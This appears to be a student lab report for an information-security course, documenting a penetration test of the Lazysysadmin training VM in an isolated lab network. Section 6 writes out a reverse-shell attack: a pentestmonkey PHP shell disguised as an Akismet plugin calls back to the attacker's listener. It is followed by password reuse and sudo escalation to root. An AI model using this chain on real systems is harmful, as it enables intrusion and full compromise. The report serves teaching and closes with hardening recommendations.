# 《信息安全学》课程实验报告

## Lazysysadmin 靶机渗透测试与系统安全评估

| 项目 | 内容 | 项目 | 内容 |
|---|---|---|---|
| 课程名称 | 信息安全学 | 专业班级 | 网络空间安全 2 班 |
| 学生姓名 | 廖川缘 | 学号 | 20241120161 |
| 实验平台 | NatNetwork + Kali 2026.2 | 评估靶机 | Lazysysadmin (10.0.2.15) |


## 一、实验环境与同一内网配置


### 1.1 VirtualBox NatNetwork 组网与端口转发设置

本实验在本地 Windows 宿主机上的 Oracle VM VirtualBox 中开展，严格限定于隔离内网环境中进行教学渗透测试与安全评估。为了同时满足两个需求：（1）让攻击机 Kali Linux 与目标靶机 Lazysysadmin（虚拟机名 vm）处于同一二层/三层内网互通；（2）允许宿主机通过 SSH 端口转发（127.0.0.1:2223 -> Kali 22 端口）远程操控 Kali 终端——实验未采用相互隔离的普通 NAT 模式，而是将两台虚拟机的网卡 1 统一挂载至同一个 VirtualBox NAT 网络（NatNetwork，网段 10.0.2.0/24），并直接在 NatNetwork 上配置 IPv4 端口转发规则：

```bash
[宿主机 Windows]  ssh -p 2223 kali@127.0.0.1
        |
        | (VirtualBox NatNetwork 端口转发: 127.0.0.1:2223 -> 10.0.2.4:22)
        v
[VirtualBox NatNetwork: 10.0.2.0/24 | 网关 10.0.2.1 | DHCP 10.0.2.3]
   |--- Kali Linux (eth0: 10.0.2.4/24, MAC 08:00:27:5A:87:BC)
   |--- Lazysysadmin 靶机 (eth0: 10.0.2.15/24, MAC 08:00:27:C7:F7:97)
```

提示：若在普通独立 NAT 模式下各自配置端口转发，VirtualBox 会为每台虚拟机创建彼此隔离的私有虚拟路由器，导致 Kali 扫描 10.0.2.0/24 时只能看见自身与网关而无法发现靶机；将端口转发规则直接绑定到共享的 NatNetwork（kali-ssh:tcp:[127.0.0.1]:2223:[10.0.2.4]:22），即可兼顾远程管理与内网同网段互联。


### 1.2 Kali 网络参数、路由、DHCP 与 SSH 监听核查

在 Kali 终端中依次检查接口 IP、默认路由、DNS 配置、NetworkManager 记录的 DHCP 服务器标识以及本地 22 端口 SSH 服务监听状态，实测命令行如下：

```bash
ip -br addr && ip route && cat /etc/resolv.conf | grep -v '^#'
grep -h dhcp_server /run/NetworkManager/devices/* && ss -tln | grep ':22 '
```

![图 1](../../screenshots/pentest_v2/01-kali-net-check.png)

*图 1  Kali 虚拟机在 NatNetwork 下的接口 IP、路由、DHCP 与 SSH 监听状态*

由图 1 可确认关键网络事实：Kali 网卡 eth0 已获取内网地址 10.0.2.4/24；默认网关为 10.0.2.1；DHCP 服务器地址为 10.0.2.3（dhcp4.dhcp_server_identifier=10.0.2.3）；且 0.0.0.0:22 处于 LISTEN 状态，确保宿主机 127.0.0.1:2223 转发链路稳定可用。


## 二、内网主机发现与靶机定位


### 2.1 Nmap 存活主机扫描（-sn 参数原理解析）

在确认 Kali 自身地址为 10.0.2.4 后，使用 Nmap 对 10.0.2.0/24 整个 C 类内网网段发起主机存活发现：

```bash
sudo nmap -sn 10.0.2.0/24
```

**参数解析：**在 Nmap 中，以 -s 开头的参数代表“扫描类型（Scan Type）”，如 -sS 为半开 SYN 扫描、-sT 为全连接扫描；而 -sn 中的 n 取自“No port scan”，即只进行 ICMP/ARP 主机存活探测而不扫描具体端口（取代早期的 -sP 参数），能够以极高速度在 3 秒内摸清内网活跃节点。

![图 2](../../screenshots/pentest_v2/02-nmap-host-discovery.png)

*图 2  使用 nmap -sn 扫描 10.0.2.0/24 网段发现全部 5 个活跃 IP*


### 2.2 排除基础网络节点并锁定靶机 IP

*图 2 显示当前网段共发现 5 个存活 IP：10.0.2.1、10.0.2.2、10.0.2.3、10.0.2.4 与 10.0.2.15。结合前文网络配置与 VirtualBox 官方手册（第 6.3 节 NatNetwork 服务规范），可逐一排除基础设施节点，精准锁定目标靶机：*

| 内网 IP | MAC 地址 | 排查依据与角色判定 | 是否目标 |
|---|---|---|---|
| 10.0.2.1 | 52:54:00:12:35:00 | ip route 显示 default via 10.0.2.1，为 NatNetwork 默认网关 | 排除（网关） |
| 10.0.2.2 | 52:54:00:12:35:00 | VirtualBox 手册 6.3 节定义的宿主机回环映射地址（Host Loopback） | 排除（宿主机映射） |
| 10.0.2.3 | 08:00:27:A5:41:DB | NetworkManager 记录 dhcp_server_identifier=10.0.2.3，为内置 DHCP 服务器 | 排除（DHCP） |
| 10.0.2.4 | 08:00:27:5A:87:BC | ip -br addr 确认本机 eth0 接口 IP，为当前 Kali 攻击机 | 排除（本机） |
| 10.0.2.15 | 08:00:27:C7:F7:97 | 剩余唯一未知 Oracle VirtualBox 虚拟主机节点，即待测靶机 | 锁定目标靶机 |


## 三、靶机端口扫描与攻击面优先级评估


### 3.1 开放端口与服务版本探测

锁定靶机 10.0.2.15 后，利用 Nmap 执行高速 TCP 端口扫描并叠加服务指纹探测（-sV），查明目标开放的所有网络服务与软件版本：

```bash
sudo nmap -sV --min-rate 5000 10.0.2.15
```

![图 3](../../screenshots/pentest_v2/03-nmap-port-service.png)

*图 3  Nmap 探测靶机 10.0.2.15 开放端口与服务指纹结果*


### 3.2 服务入口优先级分析（为何优先审计 80 与 139/445）

*图 3 显示靶机（Host: LAZYSYSADMIN，Linux 系统）共开放 6 个 TCP 端口：22（OpenSSH 6.6.1p1）、80（Apache httpd 2.4.7）、139/445（Samba smbd 3.X–4.X）、3306（MySQL）以及 6667（InspIRCd）。面对多个开放服务，制定科学排查顺序如下：*

**• 优先入口一（80 端口 HTTP Web 服务）：**Web 服务通常集成了 WordPress 等复杂 CMS 框架、数据库交互与后台插件上传机制，代码逻辑多、攻击面广，同时网页目录与响应头常会暴露管理员信息、系统路径或测试残留页面。

**• 优先入口二（139/445 端口 SMB 文件共享）：**Samba/SMB 服务用于局域网文件共享。运维人员在配置共享时常易出现两类高危疏漏——允许未认证匿名访问，以及错误地将 Web 根目录或运维备份文件直接设为共享。一旦可匿名挂载，相当于直接翻阅服务器目录结构，极易发现备忘录与数据库配置文件。

| 暂缓端口 / 服务 | 初始阶段不优先突破的原因 | 正确角色定位 |
|---|---|---|
| 22 / tcp (SSH) | OpenSSH 协议本身极难存在免认证远程代码执行漏洞；无用户名和口令时直接暴力猜解效率低且易触发锁定。 | 后期通道：待从 SMB 或 Web 中审计出明文账号与复用口令后，用于验证系统登录与权限情况。 |
| 3306 / tcp (MySQL) | 图 3 返回 MySQL (unauthorized)，说明数据库默认禁止当前主机无凭据直连，即使开放也缺少有效账密。 | 联动目标：待获取 wp-config.php 等配置文件凭据后再行核验。 |
| 6667 / tcp (IRC) | InspIRCd 聊天服务在常规企业业务中极少承担核心应用，存在高危可利用漏洞的概率远低于 Web 与 SMB。 | 备用排查：仅当 80 与 139/445 无明显突破口时再回溯排查版本号漏洞。 |


## 四、Web 目录枚举与 SMB 匿名共享安全审计


### 4.1 Gobuster 网站隐藏目录探测

针对 80 端口，使用 Gobuster 配合 Kali 内置目录字典 /usr/share/wordlists/dirb/common.txt 对 http://10.0.2.15 开展并发目录枚举（注：若未单独安装 seclists 词库，内置 dirb/common.txt 可在数秒内完成高命中率常见路径探测）：

```bash
gobuster dir -u http://10.0.2.15 -w /usr/share/wordlists/dirb/common.txt -t 40 -q --no-error
```

![图 4](../../screenshots/pentest_v2/04-gobuster-web-dir.png)

*图 4  Gobuster 对靶机 80 端口 Web 目录枚举实测截图*

由图 4 可清晰识别出靶机 Web 暴露面：（1）/wordpress/ 与 /wp/（Status: 301）证实服务器运行 WordPress 内容管理系统；（2）/phpmyadmin/（Status: 301）暴露了 MySQL Web 管理控制台；（3）/info.php 与 /robots.txt（Status: 200）直接对外暴露 PHP 运行环境详情与需隐藏的目录路径；（4）/old/、/test/ 与 /apache/（Status: 301）属于未及时清理的历史与测试残留目录。


### 4.2 SMB 匿名共享枚举与 Web 根目录越权暴露

与此同时，使用 smbclient 以空密码（-N 匿名会话）枚举靶机 139/445 端口提供的共享列表，并尝试直接列举磁盘共享 share$（Comment: Sumshare）下的文件：

```bash
smbclient -L //10.0.2.15 -N
smbclient //10.0.2.15/share$ -N -c ls
```

![图 5](../../screenshots/pentest_v2/05-smb-share-enum.png)

*图 5  smbclient 匿名枚举靶机共享列表并访问 share$ 目录内容*

*图 5 揭示了一个极为严重的安全配置缺陷：共享名 share$ 允许任意未认证用户匿名访问，并且其共享物理路径直接指向了 Apache Web 站点的根目录！目录中除包含完整的 wordpress、Backnode_files、wp、test、old 等网站源码目录外，还直接暴露了 deets.txt、robots.txt、todolist.txt 与 info.php 等明文文件。*


## 五、敏感文件核查与高危风险链分析


### 5.1 拉取并审计泄露的配置文件与备忘录

通过匿名 SMB 会话将 deets.txt、robots.txt、todolist.txt 以及核心配置文件 wordpress/wp-config.php 下载至 Kali 本地目录 ~/lazysys_audit 进行安全审计：

```bash
smbclient //10.0.2.15/share$ -N -c 'get deets.txt; get robots.txt; get todolist.txt; cd wordpress; get wp-config.php'
cat deets.txt && cat robots.txt && cat todolist.txt && grep -E 'DB_NAME|DB_USER|DB_PASSWORD|DB_HOST' wp-config.php
```

![图 6](../../screenshots/pentest_v2/06-smb-leak-audit.png)

*图 6  SMB 匿名共享泄露的口令备忘录、robots.txt、todolist.txt 与 wp-config.php*

**（1）deets.txt（运维遗留明文口令备忘录）：**文本内容“CBF Remembering all these passwords. Remember to remove this file and update your password after we push out the server. Password 12345”表明运维人员上线后遗忘了安全清理流程，直接留下弱默认口令线索。

**（2）robots.txt（隐藏目录索引）：**进一步暴露了 /old/、/test/、/TR2/ 及 /Backnode_files/ 四个隐藏路径。

**（3）todolist.txt（未落实的安全加固待办）：**内容“Prevent users from being able to view to web root using the local file browser”说明管理员已意识到浏览 Web 根目录的风险，但该加固计划始终停留在待办清单而未落地执行。

**（4）wp-config.php（WordPress 核心数据库凭据硬编码）：**配置段清晰硬编码了数据库名称 wordpress、用户名 Admin 以及密码 TogieMYSQL12345^^。从密码中的个人命名特征“Togie”可高度怀疑其存在跨业务（CMS 后台、phpMyAdmin 与系统本地账户）口令复用风险。


### 5.2 Web 管理入口暴露面确认与风险链路推演

针对前述枚举发现的两个核心后台路径，采用只读 HTTP HEAD 请求探测其对外可达性与服务端响应头：

```bash
curl -sI --max-time 8 http://10.0.2.15/wordpress/wp-login.php | head -n 8
curl -sI --max-time 8 http://10.0.2.15/phpmyadmin/ | head -n 8
```

![图 7](../../screenshots/pentest_v2/07-web-admin-surface.png)

*图 7  WordPress 登录后台与 phpMyAdmin 管理界面暴露面探测*

*图 7 显示 /wordpress/wp-login.php 与 /phpmyadmin/ 均直接对外返回 HTTP/1.1 200 OK，并泄露了较低版本的服务端组件指纹（Apache/2.4.7、PHP/5.5.9-1ubuntu4.22）。结合靶机参考架构（Lazysysadmin）进行安全威胁建模分析，可完整还原从外网信息泄露演变为整机失陷的三级风险链条（第六部分将对其逐环实测验证）：*

**风险链路一（凭据硬编码与跨服务口令复用）：**wp-config.php 泄露的凭据（Admin / TogieMYSQL12345^^）在缺乏网络隔离的前提下可直接冲击 phpMyAdmin；若 CMS 管理员或同名系统账户（如 togie）存在口令复用，攻击者无需借助复杂漏洞即可跨越身份认证边界。

**风险链路二（CMS 插件管理权限过大导致 Web 代码执行）：**WordPress 后台默认赋予管理员上传自定义插件 ZIP 压缩包与在线编辑插件源码的权限（映射目录 /wordpress/wp-content/plugins/）。若生产环境未禁用该机制，一旦后台登录失陷，即可直接导致恶意 PHP 脚本在 Web 容器（www-data）权限下执行。

**风险链路三（系统口令复用与过度 sudo 权限升级）：**由于系统开放了 22 端口 SSH 登录，若本地运维用户复用了数据库或备忘录口令，且系统 sudoers 策略过度授予普通账户 (ALL : ALL) ALL 全权执行能力，最终将引发从 Web 容器权限向 root 最高权限升级的严重失陷后果。


## 六、实战验证：后台登录、插件 GetShell 与权限提升

第五部分的风险链推演建立在三个可验证的假设之上：配置文件中泄露的凭据在 CMS 后台可复用、后台插件上传权限未被收敛、系统本地账户存在口令复用且 sudo 授权过宽。为确认这些假设在目标环境中确实成立，本节在隔离实验网络内按“后台登录 → 插件上传 GetShell → 口令复用提权”的顺序完成了全链路实测，所有操作均限定于 10.0.2.0/24 教学靶机。


### 6.1 复用数据库口令登录 WordPress 后台


### 5.1 节已从 wp-config.php 中审计出数据库账号 Admin 与口令 TogieMYSQL12345^^。按运维常见习惯，WordPress 安装时往往直接沿用该口令创建管理员账户，因此测试首先在 Kali 桌面打开 Firefox，访问靶机的 WordPress 登录入口并以前述凭据尝试登录：

```bash
http://10.0.2.15/wordpress/wp-login.php
用户名：admin
口令：  TogieMYSQL12345^^        # 复用 wp-config.php 中的 DB_PASSWORD
```

![图 8](../../screenshots/pentest_v2/08-wordpress-login.png)

*图 8  使用 wp-config.php 泄露口令在 Firefox 中尝试登录 WordPress 后台*

![图 9](../../screenshots/pentest_v2/09-wordpress-admin.png)

*图 9  登录成功进入 WordPress 后台仪表盘（右上角显示 Howdy, Admin）*

*图 8 与图 9 表明凭据复用假设成立：攻击者仅凭 Web 目录中泄露的配置文件即可获得管理员会话，全程未使用任何漏洞。后台同时显示 WordPress 4.8.1 版本信息与“WordPress 7.2 is available”升级提示，说明站点长期未更新维护，一旦后续被利用于已知漏洞攻击，风险将进一步放大。*


### 6.2 恶意插件上传 GetShell 与反弹会话建立

WordPress 默认允许管理员在后台直接上传 zip 格式插件，压缩包会被解压至 wp-content/plugins/ 目录，其中的 PHP 文件由 Web 容器（www-data）执行。因此，插件上传是后台失陷后最直接的代码执行入口。测试将 pentestmonkey 的 php-reverse-shell 改写为插件形态：把回连地址修改为 Kali 的 10.0.2.4:4444，在文件头部补充伪装为 Akismet 插件的注释信息，并重新打包为 webshell.zip：

```bash
mkdir -p webshell
cp php-reverse-shell.php webshell/shell.php
sed -i "s/127.0.0.1/10.0.2.4/; s/1234/4444/" webshell/shell.php
# 在 shell.php 开头加入 Plugin Name: Akismet Anti-Spam 插件头注释
zip -r webshell.zip webshell/
```

随后在后台依次进入【插件】→【安装插件】→【上传插件】，选择 webshell.zip 并点击 Install Now，页面返回“Plugin installed successfully.”（图 10），插件被解压至 /wordpress/wp-content/plugins/webshell/shell.php。

![图 10](../../screenshots/pentest_v2/10-plugin-install-success.png)

*图 10  在 WordPress 后台上传伪装插件 webshell.zip 并提示安装成功*

在 Kali 上启动监听，并访问已部署的插件页面触发代码执行：

```bash
nc -lvnp 4444
curl -s http://10.0.2.15/wordpress/wp-content/plugins/webshell/shell.php
```

![图 11](../../screenshots/pentest_v2/11-reverse-shell-wwwdata.png)

*图 11  触发插件页面后获得 www-data 反弹 shell 并升级为交互式 TTY*

*图 11 显示监听端收到来自 10.0.2.15 的连接，whoami、pwd、hostname 的结果分别为 www-data、/ 与 LazySysAdmin，证明恶意插件已在 Web 容器权限下执行；随后通过 python -c 'import pty;pty.spawn("/bin/bash")' 将无 TTY 的管道会话升级为具备完整终端控制的交互式 shell，为后续信息收集与提权创造条件。*


### 6.3 系统口令复用与 sudo 提权至 root

在 www-data 会话中查看 /home 目录，发现除系统账号外仅存在普通用户 togie；结合 5.1 节 deets.txt 泄露的“Password 12345”，尝试以 togie / 12345 通过 SSH 登录靶机，并使用 sudo -l 检查其授权范围：

```bash
ls /home
ssh -o WarnWeakCrypto=no togie@10.0.2.15     # 口令 12345，来自 deets.txt
sudo -l
```

![图 12](../../screenshots/pentest_v2/12-ssh-togie-sudo-l.png)

*图 12  SSH 复用口令登录 togie 并确认其拥有 (ALL : ALL) ALL 的 sudo 权限*

其中 -o WarnWeakCrypto=no 用于关闭 Kali 新版 OpenSSH 客户端对 Ubuntu 14.04 老版本服务端的弱加密算法告警（不影响认证与加密本身）。sudo -l 的输出显示 togie 拥有 (ALL : ALL) ALL 权限，即可以任意身份执行任意命令，无需再借助本地提权漏洞。执行 sudo su 并输入口令后直接获得 root shell，whoami 与 hostname 分别返回 root 与 LazySysAdmin，最后读取 /root/proof.txt 取得靶机 proof 值（图 13），至此完成从 Web 后台到系统最高权限的完整渗透链路。

![图 13](../../screenshots/pentest_v2/13-root-proof.png)

*图 13  通过 sudo su 提权至 root 并读取 /root/proof.txt*

实测结果完整复现了 5.2 节推演的三级风险链条：SMB 匿名共享与 Web 目录遗留文件泄露数据库口令 → 口令复用导致 WordPress 后台失陷 → 插件上传机制被滥用形成 Web 代码执行 → 系统账户复用同一口令且 sudo 授权过宽，最终使攻击者由 www-data 提升至 root。结果说明，本靶机无需依赖任何高危漏洞即可完成“信息泄露—后台控制—代码执行—权限提升—取证”的全过程，主要风险来自口令管理与权限配置，而非软件本身的 0day。

需要说明的是，本次验证仅在隔离的 VirtualBox NatNetwork 教学环境中进行；实际渗透测试结束后应及时删除上传的 webshell 插件、清理测试文件并重置相关账户与数据库口令，防止测试残留演变为新的安全隐患。


## 七、系统安全加固与防御修复方案

针对本次安全评估发现的 5 项典型隐患，按风险等级由高到低制定如下可落地的整改修复清单：

| 风险编号与等级 | 安全隐患描述 | 具体整改与加固方案 |
|---|---|---|
| R-01 [严重] | SMB 共享 share$ 允许匿名访问且直接映射至 Web 根目录 | 修改 /etc/samba/smb.conf，删除或禁用 share$ 对 Web 根目录的共享映射，设置 guest ok = no 与 valid users 访问控制，彻底隔离文件共享与站点代码目录。 |
| R-02 [严重] | 站点根目录遗留 deets.txt、todolist.txt 与 info.php | 立即删除 deets.txt、todolist.txt、info.php 以及 /old/、/test/ 等测试与备份目录；建立项目上线前安全检查清单（Checklist），禁止将运维备忘录存入 Web 目录。 |
| R-03 [高危] | wp-config.php 硬编码口令与跨服务口令复用风险 | 立即重置数据库 Admin、WordPress 后台及系统本地用户密码，采用 ≥16 位互不相同的随机强口令；并利用防火墙禁止 3306 端口对外暴露。 |
| R-04 [高危] | WordPress 后台及 phpMyAdmin 暴露且允许插件在线修改 | 在 wp-config.php 中追加 define('DISALLOW_FILE_EDIT', true); 与 define('DISALLOW_FILE_MODS', true); 禁用后台编辑与插件上传；通过 Apache Allow/Require 限制后台仅限运维内网 IP 访问。 |
| R-05 [中高危] | 系统用户 sudo 授权过宽及 SSH 口令暴露面未收敛 | 审计 /etc/sudoers，遵循最小权限原则撤销普通账户 (ALL : ALL) ALL 权限；配置 SSH 强制公钥认证并禁用密码登录；升级 Apache/PHP 至受支持安全版本并启用防火墙仅放行必要端口。 |


## 八、实验总结

本次围绕 Lazysysadmin 靶机开展的渗透测试与安全评估实践，完整覆盖了内网渗透测试的标准方法论：先在 VirtualBox NatNetwork 中结合端口转发搭建可控实验环境，利用 nmap 主机发现与服务指纹探测完成靶机定位与攻击面排序；随后依据端口特性优先审计 80（Web）与 139/445（SMB）入口，借助 gobuster 与 smbclient 精准定位了由“SMB 匿名共享映射 Web 根目录 + 明文备忘录遗留 + 数据库凭据硬编码”构成的复合信息泄露；最后利用泄露口令登录 WordPress 后台、以恶意插件上传取得 www-data 权限的反弹 shell，并通过 deets.txt 中的复用口令 SSH 登录 togie，借助过宽的 sudo 授权提权至 root、读取 /root/proof.txt，逐环验证了前文推演的风险链条。实验深刻说明：真实世界中的失陷往往并非源于复杂漏洞，而是源于口令复用、默认配置、敏感文件残留与最小权限缺失等基础性管理问题；“最小权限原则”“配置与业务隔离”以及“上线前敏感残留清理”是信息系统安全运维中最具性价比的防线。
